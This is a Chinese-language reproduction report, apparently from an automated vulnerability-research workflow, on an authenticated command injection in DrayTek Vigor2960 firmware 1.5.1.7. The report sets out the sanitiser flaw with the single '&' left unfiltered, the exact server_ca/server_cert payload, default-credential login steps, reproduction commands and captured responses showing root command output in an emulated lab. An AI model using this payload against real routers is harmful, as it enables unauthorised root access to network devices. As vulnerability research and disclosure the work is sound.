# VULN-openvpn-cert-cmdinj —— DrayTek Vigor2960 1.5.1.7 认证后 `check_openvpn_cert` 的 `server_ca` / `server_cert` 参数命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=check_openvpn_cert` 处理（handler vaddr 0x24d90；权限门 0x1e0d4 要求管理员会话）。读 `server_ca`、`server_cert`，只过共享清洗函数（0xad38：把 `; % \` | > 空格 ' " $ TAB LF CR` 换成 `+`、只重写连续 `&&`，**单个 `&` 原样保留**），然后拼成未加引号的 shell 命令：
  `openssl verify -CAfile %s %s 2>&1 | grep -o 'OK' || echo 'Fail'`
  经 popen 执行，输出以 `result=<output>` 形式返回
- 触发机理：`server_ca=x&id&` → shell 解析成 `openssl verify -CAfile /etc/ipsec.d/cacerts/x`、`id`、`.crt ...`，`id` 以 root 执行，stdout 进 `result=` 行；`server_cert` 同理
- 可观察现象（对照 → 触发）：
  - 认证：`action=login`（admin/admin）→ HTTP 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR`
  - 对照：`server_ca=Default&server_cert=Default` → HTTP 200，正文 `result=Fail`（无 `uid=`）
  - 上下文：触发 payload 不带会话 → HTTP 200 `{"response": {"status": -10, ...}}`
  - 触发 1：`server_ca=x&id&`、`server_cert=Default` → HTTP 200，正文含 `uid=0(root) gid=0(root)`（本次为 `result=Fail\nuid=0(root) gid=0(root)`）
  - 触发 2：`server_ca=Default`、`server_cert=x&id&` → HTTP 200，正文 `result=uid=0(root) gid=0(root)\nFail`
  - 对照 2：`server_ca=nosuchname` → HTTP 200，正文 `result=Fail`（无 `uid=`）
- 证据（本目录）：
  - `evidence/VULN-openvpn-cert-cmdinj.pcap` —— 110 帧真实 dumpcap 抓包（sha256 `a69aa8fb622fb895bd1560a3921da64769c367b9c29967cc4be6b0858aa5e811`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-openvpn-cert-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；同一 payload 无会话返回 `status -10`
- 命令输出直接回显在响应体 `result=` 行；PoC 只跑 `id`（和 `nosuchname` 对照），未做后续利用
- 容器里没有 OpenVPN 证书：正常路径走 `openssl verify` 对不存在文件报错 → `result=Fail`，不影响 `&` 注入成立
- 明确规定不覆盖：真机；`openssl verify` 的真实证书校验路径；写文件/持久化（清洗函数替换 `>`，本次未找写原语）；其他 action 的参数

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon，也不改任何配置

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-openvpn-cert-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-openvpn-cert-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-openvpn-cert-cmdinj.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-openvpn-cert-cmdinj.pcap`，110 帧，16 kB，sha256 `a69aa8fb622fb895bd1560a3921da64769c367b9c29967cc4be6b0858aa5e811`
- 本次运行 nonce：`RV-bb431abaed323434d43e9ad0`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:04:41Z`，stopped_at=`2026-12-22T04:04:45Z`，tag=`rv-VULN-openvpn-cert-cmdinj-1797912280-2470777`
- 复核：`capinfos evidence/VULN-openvpn-cert-cmdinj.pcap`；`grep -a 'RV-bb431abaed323434d43e9ad0' evidence/VULN-openvpn-cert-cmdinj.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，7 个 POST + 7 个响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=...` | 12 | 200 |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...` | 26 | 200，`admin` |
| 36 | `action=check_openvpn_cert&server_ca=Default&server_cert=Default`（对照） | 42 | 200，`result=Fail` |
| 52 | `action=check_openvpn_cert&server_ca=x%26id%26&server_cert=Default`，**无**会话（上下文） | 58 | 200，`{"response": {"status": -10, ...}}` |
| 68 | `action=check_openvpn_cert&server_ca=x%26id%26&server_cert=Default`（触发 1） | 74 | 200，`result=Fail\nuid=0(root) gid=0(root)` |
| 84 | `action=check_openvpn_cert&server_ca=Default&server_cert=x%26id%26`（触发 2） | 90 | 200，`result=uid=0(root) gid=0(root)\nFail` |
| 100 | `action=check_openvpn_cert&server_ca=nosuchname&server_cert=Default`（对照 2） | 106 | 200，`result=Fail` |

### 5.2 关键响应 / 日志

- 对照（`Default/Default`）：HTTP 200，正文 `result=Fail`
- 上下文（触发 payload，无 Cookie）：HTTP 200，83 字节 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`
- 触发 1（`server_ca=x&id&`，带会话）：HTTP 200，正文 `result=Fail\nuid=0(root) gid=0(root)`（`id` 的输出；`openssl verify` 自身只会有 OK/Fail）
- 触发 2（`server_cert=x&id&`，带会话）：HTTP 200，正文 `result=uid=0(root) gid=0(root)\nFail`
- 对照 2（`server_ca=nosuchname`）：HTTP 200，正文 `result=Fail`，无 `uid=`
- PoC 每次请求都带 `X-Repro-Nonce: RV-bb431abaed323434d43e9ad0`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200 `admin` |
| 对照 | `server_ca=Default&server_cert=Default` | 仅 `result=Fail`，无 `uid=` | 200，`result=Fail` |
| 上下文 | 触发 payload 无 Cookie | 认证拒绝，无命令输出 | 200，`status: -10` |
| 触发 1 | `server_ca=x&id&`（带会话） | 执行 `id` 并回显 root | 200，正文含 `uid=0(root) gid=0(root)` |
| 触发 2 | `server_cert=x&id&`（带会话） | 执行 `id` 并回显 root | 200，正文含 `uid=0(root) gid=0(root)` |
| 对照 2 | `server_ca=nosuchname` | 仅 `result=Fail`，无 `uid=` | 200，`result=Fail` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 需要管理员会话（PR:H）；未测低权限会话（operator/user）
- 只注入 `id` 并读取输出；未做文件写/提权/持久化，也未测 `openssl` 之外的命令
- 容器无 OpenVPN 证书，只走了「证书不存在」路径（对照即 `result=Fail`）
- 未测 `server_ca=Default` 对应的 `/etc/config/general_CA.crt` 是否存在对输出的影响；未测 `use_ssl` 等无关参数
- `evidence/VULN-openvpn-cert-cmdinj.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真）
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt2/hunt/findings/VULN-openvpn-cert-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler vaddr 0x24d90；清洗函数 0xad38；权限门 0x1e0d4；命令模板 `openssl verify -CAfile %s %s 2>&1 | grep -o 'OK' || echo 'Fail'`。反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- 相关 prior art：未见同名 action 的公告；同族 `VULN-ldap-search-dn-cmdinj` / `VULN-cert-content-injection`（同一 0xad38 清洗函数漏掉单个 `&`）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
